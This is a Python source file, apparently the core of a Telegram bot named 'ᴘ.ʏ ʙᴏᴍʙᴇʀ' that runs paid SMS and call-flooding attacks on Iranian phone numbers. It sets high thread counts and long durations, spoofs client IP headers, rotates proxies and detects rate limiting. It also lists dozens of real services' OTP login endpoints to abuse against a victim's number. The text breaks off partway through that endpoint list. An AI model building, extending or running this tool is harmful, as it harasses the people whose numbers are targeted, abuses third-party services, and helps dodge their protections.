#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ᴘ.ʏ ʙᴏᴍʙᴇʀ — CORE"""

from __future__ import annotations

import logging, os, random, re, socket, sqlite3, threading, time, zlib
from collections import deque
from concurrent.futures import ThreadPoolExecutor, wait
from datetime import datetime, timedelta, timezone
from urllib.parse import urlsplit

import requests
from requests.adapters import HTTPAdapter
from urllib3.exceptions import InsecureRequestWarning

requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

log = logging.getLogger("pybomber")
BRAND = "ᴘ.ʏ ʙᴏᴍʙᴇʀ"
VERSION = "𝟸.𝟸 𝙱𝚎𝚝𝚊"
TEHRAN = timezone(timedelta(hours=3, minutes=30))


def _env(k, d=""):
    return (os.getenv(k) or d).strip()


def _int(k, d):
    try:
        return int(_env(k, str(d)))
    except ValueError:
        return d


def _bool(k, d=False):
    return _env(k, "1" if d else "0").lower() in ("1", "true", "yes", "on")


BOT_TOKEN = _env("BOT_TOKEN")
OWNER_IDS = [int(x) for x in re.split(r"[,\s]+", _env("OWNER_IDS")) if x.isdigit()]
FORCE_CHANNELS = [c.lstrip("@") for c in re.split(r"[,\s]+", _env("FORCE_CHANNELS")) if c]
DB_PATH = _env("DB_PATH", "data/pybomber.db")

MIN_DURATION = _int("MIN_DURATION", 5)
MAX_DURATION = _int("MAX_DURATION", 10800)
MAX_COUNT = _int("MAX_COUNT", 5000)
DEFAULT_THREADS = _int("DEFAULT_THREADS", 600)
MAX_THREADS = _int("MAX_THREADS", 2000)
COOLDOWN = _int("COOLDOWN", 20)
REQUEST_TIMEOUT = _int("REQUEST_TIMEOUT", 4)
API_VARIANTS = _int("API_VARIANTS", 2)
STALL_LIMIT = _int("STALL_LIMIT", 90)
LOG_REQUESTS = _bool("LOG_REQUESTS", False)
FREE_DAILY_QUOTA = _int("FREE_DAILY_QUOTA", 1)
MAX_ATTACKS_PER_USER = _int("MAX_ATTACKS_PER_USER", 1)
MAX_ATTACKS_PER_OWNER = _int("MAX_ATTACKS_PER_OWNER", 3)
HEALTH_PROBE = _int("HEALTH_PROBE", 160)

DURATION_PRESETS = [30, 60, 180, 600, 1800, 5400]
COUNT_PRESETS = [10, 25, 50, 100, 250]

OK, LIMITED, FAILED = "ok", "limited", "failed"

LEVELS = {
    "special": {"label": "ویژه", "rate": 0.0, "threads": DEFAULT_THREADS, "cap": 800},
    "normal": {"label": "معمولی", "rate": 5.0, "threads": 120, "cap": 200},
    "weak": {"label": "ضعیف", "rate": 0.2, "threads": 6, "cap": 12},
}
LEVEL_ORDER = ["special", "normal", "weak"]
MODES = {"SMS": "sᴍs ʙᴏᴍʙᴇʀ", "CALL": "ᴄᴀʟʟ ʙᴏᴍʙᴇʀ", "NUCLEAR": "sᴍs + ᴄᴀʟʟ ʙᴏᴍʙᴇʀ"}
METHODS = {"c": "حمله با تعداد", "d": "حمله با زمان", "s": "زمان‌بندی حمله"}
METHOD_ORDER = ["c", "d", "s"]

socket.setdefaulttimeout(REQUEST_TIMEOUT)
_PHONE_RE = re.compile(r"^09\d{9}$")


def normalize_phone(raw):
    n = re.sub(r"[\s\-()+.]", "", raw or "")
    if n.startswith("0098"):
        n = n[4:]
    if n.startswith("98") and len(n) == 12:
        n = "0" + n[2:]
    elif n.startswith("9") and len(n) == 10:
        n = "0" + n
    elif n and not n.startswith("0") and len(n) == 10:
        n = "0" + n
    return n


def is_valid_phone(raw):
    return bool(_PHONE_RE.match(normalize_phone(raw)))


def g2j(gy, gm, gd):
    dm = [0, 31, 59, 90, 120, 151, 181, 212, 243, 273, 304, 334]
    gy2 = gy + 1 if gm > 2 else gy
    days = (355666 + 365 * gy + (gy2 + 3) // 4 - (gy2 + 99) // 100
            + (gy2 + 399) // 400 + gd + dm[gm - 1])
    jy = -1595 + 33 * (days // 12053)
    days %= 12053
    jy += 4 * (days // 1461)
    days %= 1461
    if days > 365:
        jy += (days - 1) // 365
        days = (days - 1) % 365
    if days < 186:
        return jy, 1 + days // 31, 1 + days % 31
    return jy, 7 + (days - 186) // 30, 1 + (days - 186) % 30


def j2g(jy, jm, jd):
    jy += 1595
    days = -355668 + 365 * jy + (jy // 33) * 8 + ((jy % 33) + 3) // 4 + jd
    days += (jm - 1) * 31 if jm < 7 else (jm - 7) * 30 + 186
    gy = 400 * (days // 146097)
    days %= 146097
    if days > 36524:
        days -= 1
        gy += 100 * (days // 36524)
        days %= 36524
        if days >= 365:
            days += 1
    gy += 4 * (days // 1461)
    days %= 1461
    if days > 365:
        gy += (days - 1) // 365
        days = (days - 1) % 365
    gd = days + 1
    leap = 29 if ((gy % 4 == 0 and gy % 100 != 0) or gy % 400 == 0) else 28
    ms = [0, 31, leap, 31, 30, 31, 30, 31, 31, 30, 31, 30, 31]
    gm = 0
    while gm < 13 and gd > ms[gm]:
        gd -= ms[gm]
        gm += 1
    return gy, gm, gd


def jalali_str(offset=0):
    now = datetime.now(TEHRAN) + timedelta(days=offset)
    jy, jm, jd = g2j(now.year, now.month, now.day)
    return f"{jy:04d}/{jm:02d}/{jd:02d}"


def jalali_to_timestamp(jdate, hour, minute):
    jy, jm, jd = (int(x) for x in jdate.split("/"))
    gy, gm, gd = j2g(jy, jm, jd)
    return int(datetime(gy, gm, gd, hour, minute, tzinfo=TEHRAN).timestamp())


def jalali_pretty(jdate):
    jy, jm, jd = (int(x) for x in jdate.split("/"))
    return f"{jd:02d}/{jm:02d}/{jy}"


# ── طبقه‌بند پاسخ ──
OK_TOKENS = (
    b'"ok":true', b'"status":true', b'"success":true', b'"result":true',
    b'"error":false', b'"error":null', b'"status":"ok"', b'"status":"success"',
    b'"code":200', b'"code":0', b'"issuccess":true', b'"successful":true',
    b'"sent":true', b'"done":true', b'"result":"ok"',
    "موفق".encode(), "ارسال شد".encode(), "کد ارسال".encode(), "کد تایید".encode(),
    "پیامک ارسال".encode(), "کد برای شما".encode(), "ارسال گردید".encode(),
)
LIMIT_TOKENS = (
    b'too many', b'too_many', b'toomany', b'rate limit', b'rate_limit', b'ratelimit',
    b'limit exceeded', b'try later', b'try again later', b'429',
    "تعداد درخواست".encode(), "محدود".encode(), "بعدا تلاش".encode(),
)
FAIL_TOKENS = (
    b'"ok":false', b'"status":false', b'"success":false', b'"result":false',
    b'"issuccess":false', b'"error":true', b'invalid phone', b'invalid number',
    b'invalid mobile', b'not found', b'captcha', b'blocked', b'expired',
    b'unauthorized', b'forbidden',
    "نامعتبر".encode(), "شماره اشتباه".encode(), "منقضی".encode(),
    "وجود ندارد".encode(), "ثبت نشده".encode(),
)
FAIL_STATUS = (400, 401, 403, 404, 405, 409, 410, 415, 422, 423, 426)


def classify(status, body):
    if status == 429:
        return LIMITED
    if status >= 500:
        return FAILED
    if status in FAIL_STATUS:
        if any(t in body for t in LIMIT_TOKENS):
            return LIMITED
        if any(t in body for t in OK_TOKENS):
            return OK
        return FAILED
    if status >= 400:
        return FAILED
    if not body:
        return OK
    if any(t in body for t in LIMIT_TOKENS):
        return LIMITED
    if any(t in body for t in FAIL_TOKENS):
        return OK if any(t in body for t in OK_TOKENS) else FAILED
    return OK


# ── آی‌پی و پروکسی ──
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Linux; Android 14; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
]

IR_PREFIX = ["5", "31", "37", "46", "62", "78", "85", "91", "94", "151",
             "176", "178", "185", "188", "217", "2", "80", "86", "89", "109"]
FOR_PREFIX = ["77", "95", "141", "213", "87", "92", "93", "149", "163", "164",
              "193", "194", "195", "212", "81", "82", "83", "84", "88", "90"]
IP_POOL = [f"{random.choice(IR_PREFIX + FOR_PREFIX)}.{random.randint(1, 254)}."
           f"{random.randint(0, 255)}.{random.randint(1, 254)}" for _ in range(1400)]

# پروکسی فقط اگر PROXIES ست شده باشد؛ پیش‌فرض مستقیم
PROXY_LIST = [p.strip() for p in re.split(r"[,\n]+", _env("PROXIES")) if p.strip()]

_px_lock = threading.Lock()
_px_cur = 0


def next_proxy():
    global _px_cur
    if not PROXY_LIST:
        return None
    with _px_lock:
        p = PROXY_LIST[_px_cur % len(PROXY_LIST)]
        _px_cur += 1
    return {"http": p, "https": p}


def spoof_headers():
    ip = random.choice(IP_POOL)
    return {
        "User-Agent": random.choice(USER_AGENTS),
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "fa-IR,fa;q=0.9,en;q=0.8",
        "Connection": "keep-alive",
        "Cache-Control": "no-cache",
        "X-Forwarded-For": ip, "X-Real-IP": ip, "CF-Connecting-IP": ip,
        "Client-IP": ip, "True-Client-IP": ip, "X-Client-IP": ip,
    }


def _session(pool_maxsize=64):
    s = requests.Session()
    ad = HTTPAdapter(pool_connections=48, pool_maxsize=max(16, pool_maxsize), max_retries=0)
    s.mount("https://", ad)
    s.mount("http://", ad)
    return s


# ── ذخیره‌سازی ──
SCHEMA = """
CREATE TABLE IF NOT EXISTS users(id INTEGER PRIMARY KEY, username TEXT, first_name TEXT,
 joined_at INTEGER, last_seen INTEGER, is_blocked INTEGER DEFAULT 0, plan TEXT DEFAULT 'free',
 plan_until INTEGER DEFAULT 0, daily_used INTEGER DEFAULT 0, daily_date TEXT DEFAULT '',
 total_attacks INTEGER DEFAULT 0, total_sent INTEGER DEFAULT 0);
CREATE TABLE IF NOT EXISTS attacks(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER,
 target TEXT, mode TEXT, level TEXT DEFAULT 'weak', duration INTEGER, sent INTEGER,
 failed INTEGER, limited INTEGER DEFAULT 0, calls INTEGER, started INTEGER, ended INTEGER);
CREATE TABLE IF NOT EXISTS blacklist(phone TEXT PRIMARY KEY, added_by INTEGER, added_at INTEGER, reason TEXT);
CREATE TABLE IF NOT EXISTS api_scores(key TEXT PRIMARY KEY, score INTEGER DEFAULT 0,
 ema REAL DEFAULT 0, ok INTEGER DEFAULT 0, fail INTEGER DEFAULT 0, updated INTEGER);
CREATE TABLE IF NOT EXISTS jobs(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER,
 target TEXT, mode TEXT, level TEXT, duration INTEGER, amount INTEGER, run_at INTEGER,
 status TEXT DEFAULT 'pending');
CREATE TABLE IF NOT EXISTS tickets(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER,
 created INTEGER, status TEXT DEFAULT 'open');
CREATE TABLE IF NOT EXISTS sent_msgs(id INTEGER PRIMARY KEY AUTOINCREMENT, user_id INTEGER,
 msg_id INTEGER, kind TEXT DEFAULT 'dm', created INTEGER);
CREATE TABLE IF NOT EXISTS settings(key TEXT PRIMARY KEY, value TEXT);
CREATE INDEX IF NOT EXISTS ix_att ON attacks(user_id, id DESC);
CREATE INDEX IF NOT EXISTS ix_job ON jobs(status, run_at);
"""


class Store:
    def __init__(self, path):
        self.path = path
        d = os.path.dirname(path)
        if d:
            os.makedirs(d, exist_ok=True)
        self._local = threading.local()
        self._w = threading.Lock()
        self._bl = threading.Lock()
        self._blacklist = set()
        self._init()

    def _c(self):
        c = getattr(self._local, "c", None)
        if c is None:
            c = sqlite3.connect(self.path, timeout=30, check_same_thread=False)
            c.row_factory = sqlite3.Row
            for p in ("journal_mode=WAL", "synchronous=NORMAL", "busy_timeout=30000"):
                c.execute(f"PRAGMA {p}")
            self._local.c = c
        return c

    def _x(self, sql, params=()):
        with self._w:
            c = self._c()
            cur = c.execute(sql, params)
            c.commit()
            return cur

    def _init(self):
        with self._w:
            c = self._c()
            c.executescript(SCHEMA)
            self._mig(c)
            c.commit()
        with self._bl:
            self._blacklist = {r["phone"] for r in self._c().execute("SELECT phone FROM blacklist")}

    @staticmethod
    def _mig(c):
        cols = {r["name"] for r in c.execute("PRAGMA table_info(users)")}
        for n, ddl in (("plan", "ALTER TABLE users ADD COLUMN plan TEXT DEFAULT 'free'"),
                       ("plan_until", "ALTER TABLE users ADD COLUMN plan_until INTEGER DEFAULT 0"),
                       ("daily_used", "ALTER TABLE users ADD COLUMN daily_used INTEGER DEFAULT 0"),
                       ("daily_date", "ALTER TABLE users ADD COLUMN daily_date TEXT DEFAULT ''")):
            if n not in cols:
                c.execute(ddl)
        a = {r["name"] for r in c.execute("PRAGMA table_info(attacks)")}
        if "limited" not in a:
            c.execute("ALTER TABLE attacks ADD COLUMN limited INTEGER DEFAULT 0")
        if "level" not in a:
            c.execute("ALTER TABLE attacks ADD COLUMN level TEXT DEFAULT 'weak'")
        s = {r["name"] for r in c.execute("PRAGMA table_info(api_scores)")}
        if "ema" not in s:
            c.execute("ALTER TABLE api_scores ADD COLUMN ema REAL DEFAULT 0")

    def touch(self, uid, un, fn):
        now = int(time.time())
        self._x("""INSERT INTO users(id,username,first_name,joined_at,last_seen) VALUES(?,?,?,?,?)
                   ON CONFLICT(id) DO UPDATE SET username=excluded.username,
                   first_name=excluded.first_name,last_seen=excluded.last_seen""",
                (uid, un or "", fn or "", now, now))

    def user(self, uid):
        r = self._c().execute("SELECT * FROM users WHERE id=?", (uid,)).fetchone()
        return dict(r) if r else None

    def block(self, uid, st):
        self._x("UPDATE users SET is_blocked=? WHERE id=?", (1 if st else 0, uid))

    def users(self):
        return [dict(r) for r in self._c().execute("SELECT * FROM users ORDER BY joined_at DESC")]

    def plan(self, uid):
        u = self.user(uid)
        if not u or u.get("plan") != "premium":
            return "free"
        un = u.get("plan_until") or 0
        return "premium" if (un == 0 or un > int(time.time())) else "free"

    def plan_until(self, uid):
        return (self.user(uid) or {}).get("plan_until") or 0

    def set_plan(self, uid, days=0):
        self._x("UPDATE users SET plan='premium', plan_until=? WHERE id=?",
                (0 if days <= 0 else int(time.time()) + days * 86400, uid))

    def revoke(self, uid):
        self._x("UPDATE users SET plan='free', plan_until=0 WHERE id=?", (uid,))

    def quota(self, uid):
        if self.plan(uid) == "premium":
            return None
        u = self.user(uid) or {}
        today = time.strftime("%Y-%m-%d")
        used = u.get("daily_used", 0) if u.get("daily_date") == today else 0
        return max(0, FREE_DAILY_QUOTA - used)

    def consume(self, uid):
        if self.plan(uid) == "premium":
            return
        today = time.strftime("%Y-%m-%d")
        u = self.user(uid) or {}
        if u.get("daily_date") != today:
            self._x("UPDATE users SET daily_date=?, daily_used=1 WHERE id=?", (today, uid))
        else:
            self._x("UPDATE users SET daily_used=daily_used+1 WHERE id=?", (uid,))

    def log_attack(self, uid, t, m, lv, d, s, f, lim, cl):
        now = int(time.time())
        self._x("""INSERT INTO attacks(user_id,target,mode,level,duration,sent,failed,limited,calls,started,ended)
                   VALUES(?,?,?,?,?,?,?,?,?,?,?)""", (uid, t, m, lv, d, s, f, lim, cl, now - d, now))
        self._x("UPDATE users SET total_attacks=total_attacks+1,total_sent=total_sent+? WHERE id=?", (s, uid))

    def user_attacks(self, uid, n=8):
        return [dict(r) for r in self._c().execute(
            "SELECT * FROM attacks WHERE user_id=? ORDER BY id DESC LIMIT ?", (uid, n))]

    def user_totals(self, uid):
        r = self._c().execute("""SELECT COUNT(*) c, COALESCE(SUM(sent),0) s,
            COALESCE(SUM(failed),0) f, COALESCE(SUM(limited),0) l,
            COALESCE(SUM(calls),0) cl FROM attacks WHERE user_id=?""", (uid,)).fetchone()
        return dict(r)

    def totals(self):
        r = self._c().execute("""SELECT (SELECT COUNT(*) FROM users) users,
            (SELECT COUNT(*) FROM attacks) attacks, (SELECT COALESCE(SUM(sent),0) FROM attacks) sent,
            (SELECT COALESCE(SUM(failed),0) FROM attacks) failed,
            (SELECT COUNT(*) FROM attacks WHERE mode='CALL') calls,
            (SELECT COUNT(*) FROM users WHERE plan='premium') premium,
            (SELECT COUNT(*) FROM tickets WHERE status='open') tickets""").fetchone()
        return {**dict(r), "blacklist": self.bl_size()}

    def bl_size(self):
        with self._bl:
            return len(self._blacklist)

    def blocked(self, phone):
        with self._bl:
            return normalize_phone(phone) in self._blacklist

    def bl_add(self, phone, by, reason=""):
        p = normalize_phone(phone)
        self._x("INSERT OR REPLACE INTO blacklist(phone,added_by,added_at,reason) VALUES(?,?,?,?)",
                (p, by, int(time.time()), reason))
        with self._bl:
            self._blacklist.add(p)
        return p

    def bl_del(self, phone):
        p = normalize_phone(phone)
        cur = self._x("DELETE FROM blacklist WHERE phone=?", (p,))
        ok = cur.rowcount > 0
        with self._bl:
            self._blacklist.discard(p)
        return ok

    def bl_list(self, n=40):
        return [dict(r) for r in self._c().execute(
            "SELECT * FROM blacklist ORDER BY added_at DESC LIMIT ?", (n,))]

    def scores(self):
        try:
            rows = self._c().execute("SELECT key, score, ema FROM api_scores").fetchall()
            return {r["key"]: (r["score"], r["ema"] or 0.0) for r in rows}
        except sqlite3.Error:
            return {}

    def save_scores(self, sc):
        if not sc:
            return
        now = int(time.time())
        with self._w:
            c = self._c()
            c.executemany("""INSERT INTO api_scores(key,score,updated) VALUES(?,?,?)
                             ON CONFLICT(key) DO UPDATE SET score=excluded.score,updated=excluded.updated""",
                          [(k, int(v), now) for k, v in sc.items()])
            c.commit()

    def save_ema(self, ema):
        if not ema:
            return
        now = int(time.time())
        with self._w:
            c = self._c()
            c.executemany("""INSERT INTO api_scores(key,ema,updated) VALUES(?,?,?)
                             ON CONFLICT(key) DO UPDATE SET ema=excluded.ema,updated=excluded.updated""",
                          [(k, round(v, 4), now) for k, v in ema.items()])
            c.commit()

    def set_score(self, key, score):
        self._x("""INSERT INTO api_scores(key,score,updated) VALUES(?,?,?)
                   ON CONFLICT(key) DO UPDATE SET score=excluded.score,updated=excluded.updated""",
                (key, int(score), int(time.time())))

    def set_scores_bulk(self, pairs):
        if not pairs:
            return
        now = int(time.time())
        with self._w:
            c = self._c()
            c.executemany("""INSERT INTO api_scores(key,score,updated) VALUES(?,?,?)
                             ON CONFLICT(key) DO UPDATE SET score=excluded.score,updated=excluded.updated""",
                          [(k, int(v), now) for k, v in pairs])
            c.commit()

    def purge_dead(self, threshold=-30):
        return self._x("DELETE FROM api_scores WHERE score<=?", (threshold,)).rowcount

    def top(self, n=10, best=True):
        o = "DESC" if best else "ASC"
        return [dict(r) for r in self._c().execute(
            f"SELECT key,score,ema FROM api_scores ORDER BY score {o} LIMIT ?", (n,))]

    def get_set(self, k, d="0"):
        r = self._c().execute("SELECT value FROM settings WHERE key=?", (k,)).fetchone()
        return r["value"] if r else d

    def set_set(self, k, v):
        self._x("INSERT OR REPLACE INTO settings(key,value) VALUES(?,?)", (k, str(v)))

    def add_job(self, uid, t, m, lv, d, a, at):
        return self._x("""INSERT INTO jobs(user_id,target,mode,level,duration,amount,run_at)
                          VALUES(?,?,?,?,?,?,?)""", (uid, t, m, lv, d, a, at)).lastrowid

    def due_jobs(self):
        return [dict(r) for r in self._c().execute(
            "SELECT * FROM jobs WHERE status='pending' AND run_at<=?", (int(time.time()),))]

    def job_status(self, jid, st):
        self._x("UPDATE jobs SET status=? WHERE id=?", (st, jid))

    def del_job(self, jid, uid):
        return self._x("DELETE FROM jobs WHERE id=? AND user_id=? AND status='pending'",
                       (jid, uid)).rowcount

    def user_jobs(self, uid, n=5):
        return [dict(r) for r in self._c().execute(
            "SELECT * FROM jobs WHERE user_id=? ORDER BY id DESC LIMIT ?", (uid, n))]

    def new_ticket(self, uid):
        return self._x("INSERT INTO tickets(user_id,created) VALUES(?,?)", (uid, int(time.time()))).lastrowid

    def close_ticket(self, tid):
        self._x("UPDATE tickets SET status='closed' WHERE id=?", (tid,))

    def add_sent(self, uid, mid, kind="dm"):
        self._x("INSERT INTO sent_msgs(user_id,msg_id,kind,created) VALUES(?,?,?,?)",
                (uid, mid, kind, int(time.time())))

    def last_sent(self, kind="bc", n=5000):
        return [dict(r) for r in self._c().execute(
            "SELECT * FROM sent_msgs WHERE kind=? ORDER BY id DESC LIMIT ?", (kind, n))]

    def clear_sent(self, kind):
        self._x("DELETE FROM sent_msgs WHERE kind=?", (kind,))


store = Store(DB_PATH)


# ── سرویس‌ها ──
def _mk(name, url, method, kind, body, call):
    params = body if kind == "params" else {}
    data = None if kind == "params" else body
    return {"key": f"{method}:{zlib.crc32(url.encode()):08x}", "name": name, "url": url,
            "method": method, "kind": kind, "body": data, "params": params, "call": call}


RAW = [
("Snapp","https://app.snapp.taxi/api/api-passenger-oauth/v3/mutotp","POST","json",{"cellphone":"{phone}"},False),
("Snapp V2","https://app.snapp.taxi/api/api-passenger-oauth/v2/otp","POST","json",{"cellphone":"{phone_full}"},False),
("Tap30","https://tap33.me/api/v2/user","POST","json",{"credential":{"phoneNumber":"{phone_zero}","role":"PASSENGER"}},False),
("Divar","https://api.divar.ir/v5/auth/authenticate","POST","json",{"phone":"{phone}"},False),
("SnappFood","https://snappfood.ir/mobile/v2/user/loginMobileWithNoPass","POST","json",{"cellphone":"{phone_zero}","client":"PWA"},False),
("Torob","https://api.torob.com/a/phone/send-pin/","GET","params",{"phone_number":"{phone_zero}"},False),
("Gap","https://core.gap.im/v1/user/add.json","GET","params",{"mobile":"{phone_full}"},False),
("Sheypoor","https://www.sheypoor.com/auth","POST","form",{"username":"{phone_zero}"},False),
("AliBaba","https://ws.alibaba.ir/api/v3/account/mobile/otp","POST","json",{"phoneNumber":"{phone_zero}"},False),
("SnappMarket","https://api.snapp.market/mart/v1/user/loginMobileWithNoPass","POST","params",{"cellphone":"{phone_zero}"},False),
("GapFilm","https://core.gapfilm.ir/api/v3.1/Account/Login","POST","json",{"Type":3,"Username":"{phone}","SourceChannel":"GF_WebSite"},False),
("FilmNet","https://api-v2.filmnet.ir/access-token/users/{phone_full}/otp","GET","none",{},False),
("DrDr","https://drdr.ir/api/registerEnrollment/sendDisposableCode","POST","params",{"phoneNumber":"{phone_full}","userType":"PATIENT"},False),
("Banimode","https://mobapi.banimode.com/api/v2/auth/request","POST","json",{"phone":"{phone_zero}"},False),
("Nobat","https://nobat.ir/api/public/patient/login/phone","POST","form",{"mobile":"{phone_zero}"},False),
("Alopeyk","https://api.alopeyk.com/api/v2/login?platform=pwa","POST","json",{"type":"CUSTOMER","phone":"{phone}"},False),
("ShahrFarsh","https://shahrfarsh.com/Account/Login","POST","form",{"phoneNumber":"{phone_zero}"},False),
("SnappExpress","https://api.snapp.express/mobile/v4/user/loginMobileWithNoPass","POST","form",{"cellphone":"{phone_zero}"},False),
("Azki","https://www.azki.com/api/vehicleorder/v2/app/auth/check-login-availability/","POST","json",{"phoneNumber":"{phone_zero}"},False),
("DigikalaJet","https://api.digikalajet.ir/user/login-register/","POST","json",{"phone":"{phone_zero}"},False),
("Ostadkar","https://api.ostadkr.com/login","POST","json",{"mobile":"{phone_zero}"},False),
("Miare","https://www.miare.ir/api/otp/driver/request/","POST","json",{"phone_number":"{phone_zero}"},False),
("Taaghche","https://gw.taaghche.com/v4/site/auth/login","POST","json",{"contact":"{phone_zero}","forceOtp":False},False),
("Mobit","https://api.mobit.ir/api/web/v8/register/register","POST","json",{"number":"{phone_zero}"},False),
("Jabama","https://taraazws.jabama.com/api/v4/account/send-code","POST","json",{"mobile":"{phone_zero}"},False),
("Ghabzino","https://application2.billingsystem.ayantech.ir/WebServices/Core.svc/requestActivationCode","POST","json",{"Parameters":{"ApplicationType":"Web","MobileNumber":"{phone_zero}"}},False),
("Komodaa","https://api.komodaa.com/api/v2.6/loginRC/request","POST","json",{"phone_number":"{phone_zero}"},False),
("BarghMan","https://uiapi2.saapa.ir/api/otp/sendCode","POST","json",{"mobile":"{phone_zero}"},False),
("Vandar","https://api.vandar.io/account/v1/check/mobile","POST","json",{"mobile":"{phone_zero}"},False),
("Pinorest","https://api.pinorest.com/frontend/auth/login/mobile","POST","json",{"mobile":"{phone_zero}"},False),
("Tetherland","https://service.tetherland.com/api/v5/login-register","POST","json",{"mobile":"{phone_zero}"},False),
("Classino","https://student.classino.com/otp/v1/api/login","POST","json",{"mobile":"{phone_zero}"},False),
("Behtarino","https://bck.behtarino.com/api/v1/users/jwt_phone_verification/","POST","json",{"phone":"{phone_zero}"},False),
("Bit24","https://bit24.cash/auth/bit24/api/v3/auth/check-mobile","POST","json",{"mobile":"{phone_zero}","contry_code":"98"},False),
("Okala","https://api-react.okala.com/C/CustomerAccount/OTPRegister","POST","json",{"mobile":"{phone_zero}","deviceTypeCode":0,"confirmTerms":True,"notRobot":False},False),
("Beroozmart","https://api.beroozmart.com/api/pub/account/send-otp","POST","json",{"mobile":"{phone_zero}","sendViaSms":True},False),
("Itoll","https://app.itoll.com/api/v1/auth/login","POST","json",{"mobile":"{phone_zero}"},False),
("Pinket","https://pinket.com/api/cu/v2/phone-verification","POST","json",{"phoneNumber":"{phone_zero}"},False),
("MrBilit","https://auth.mrbilit.com/api/login/exists/v2","GET","params",{"mobileOrEmail":"{phone_zero}","source":2,"sendTokenIfNot":"true"},False),
("HamrahMechanic","https://www.hamrah-mechanic.com/api/v1/membership/otp","POST","json",{"PhoneNumber":"{phone_zero}"},False),
("Lendo","https://api.lendo.ir/api/customer/auth/send-otp","POST","json",{"mobile":"{phone_zero}"},False),
("Fidibo","https://fidibo.com/user/login-by-sms","POST","form_str","mobile_number={phone}&country_code=ir",False),
("Khodro45","https://khodro45.com/api/v1/customers/otp/","POST","json",{"mobile":"{phone_zero}"},False),
("Pateh","https://api.pateh.com/api/v1/LoginOrRegister","POST","json",{"mobile":"{phone_zero}"},False),
("Ketabchi","https://ketabchi.com/api/v1/auth/requestVerificationCode","POST","json",{"auth":{"phoneNumber":"{phone_zero}"}},False),
("RayanErtebat","https://pay.rayanertebat.ir/api/User/Otp","POST","json",{"mobileNo":"{phone_zero}"},False),
("Bimito","https://bimito.com/api/vehicleorder/v2/app/auth/login-with-verify-code","POST","json",{"phoneNumber":"{phone_zero}","isResend":False},False),
("Pindo","https://api.pindo.ir/v1/user/login-register/","POST","json",{"phone":"{phone_zero}"},False),
("Delino","https://www.delino.com/user/register","POST","json",{"mobile":"{phone_zero}"},False),
("Zoodex","https://admin.zoodex.ir/api/v1/login/check","POST","json",{"mobile":"{phone_zero}"},False),
("Kukala","https://api.kukala.ir/api/user/Otp","POST","json",{"phoneNumber":"{phone_zero}"},False),
("Baskool","https://www.buskool.com/send_verification_code","POST","json",{"phone":"{phone_zero}"},False),
("3tex","https://3tex.io/api/1/users/validation/mobile","POST","json",{"receptorPhone":"{phone_zero}"},False),
("DeniizShop","https://deniizshop.com/api/v1/sessions/login_request","POST","json",{"mobile_number":"{phone_zero}"},False),
("Flightio","https://flightio.com/bff/Authentication/CheckUserKey","POST","json",{"userKey":"{phone_zero}"},False),
("AbanTether","https://abantether.com/users/register/phone/send/","POST","json",{"phoneNumber":"{phone_zero}"},False),
("Pooleno","https://api.pooleno.ir/v1/auth/check-mobile","POST","json",{"mobile":"{phone_zero}"},False),
("BitBarg","https://api.bitbarg.com/api/v1/authentication/registerOrLogin","POST","json",{"phone":"{phone_zero}"},False),
("Chamedoon","https://chamedoon.com/api/v1/membership/guest/request_mobile_verification","POST","json",{"mobile":"{phone_zero}"},False),
("Kilid","https://server.kilid.com/global_auth_api/v1.0/authenticate/login/realm/otp/start?realm=PORTAL","POST","json",{"mobile":"{phone_zero}"},False),
("Otaghak","https://core.otaghak.com/odata/Otaghak/Users/SendVerificationCode","POST","json",{"userName":"{phone_zero}"},False),
("Shab","https://www.shab.ir/api/fa/sandbox/v_1_4/auth/enter-mobile","POST","json",{"mobile":"{phone_zero}"},False),
("Raybit","https://api.raybit.net:3111/api/v1/authentication/register/mobile","POST","json",{"mobile":"{phone_zero}"},False),
("FarviShop","https://farvi.shop/api/v1/sessions/login_request","POST","json",{"mobile_phone":"{phone_zero}"},False),
("Namava","https://www.namava.ir/api/v1.0/accounts/registrations/by-phone/request","POST","json",{"UserName":"{phone_zero}"},False),
("Simkhan","https://www.simkhanapi.ir/api/users/registerV2","POST","json",{"mobileNumber":"{phone_zero}"},False),
("Digikala","https://api.digikala.com/v1/user/authenticate/","POST","json",{"username":"{phone_zero}"},False),
("Tikban","https://tikban.com/Account/LoginAndRegister","POST","json",{"cellPhone":"{phone_zero}"},False),
("Khanoumi","https://www.khanoumi.com/accounts/sendotp","POST","json",{"mobile":"{phone_zero}"},False),
("RojaShop","https://rojashop.com/api/auth/sendOtp","POST","json",{"mobile":"{phone_zero}"},False),
("Rokla","https://api.rokla.ir/api/request/otp","POST","json",{"mobile":"{phone_zero}"},False),
("Pezeshket","https://api.pezeshket.com/core/v1/auth/requestCode","POST","json",{"mobileNumber":"{phone_zero}"},False),
("Virgool","https://virgool.io/api/v1.4/auth/verify","POST","json",{"method":"phone","identifier":"{phone_zero}"},False),
("Timcheh","https://api.timcheh.com/auth/otp/send","POST","json",{"mobile":"{phone_zero}"},False),
("Paklean","https://client.api.paklean.com/user/resendCode","POST","json",{"username":"{phone_zero}"},False),
("Daal","https://daal.co/api/authentication/login-register/method/phone-otp/user-role/customer/verify-request","POST","json",{"phone":"{phone_zero}"},False),
("Bimebazar","https://bimebazar.com/accounts/api/login_sec/","POST","json",{"username":"{phone_zero}"},False),
("Shad","https://shadmessenger12.iranlms.ir/","POST","json",{"api_version":"3","method":"sendCode","data":{"phone_number":"098{phone}","send_type":"SMS"}},False),
("Emtiaz","https://web.emtiyaz.app/json/login","POST","form_str","send=1&cellphone={phone_zero}",False),
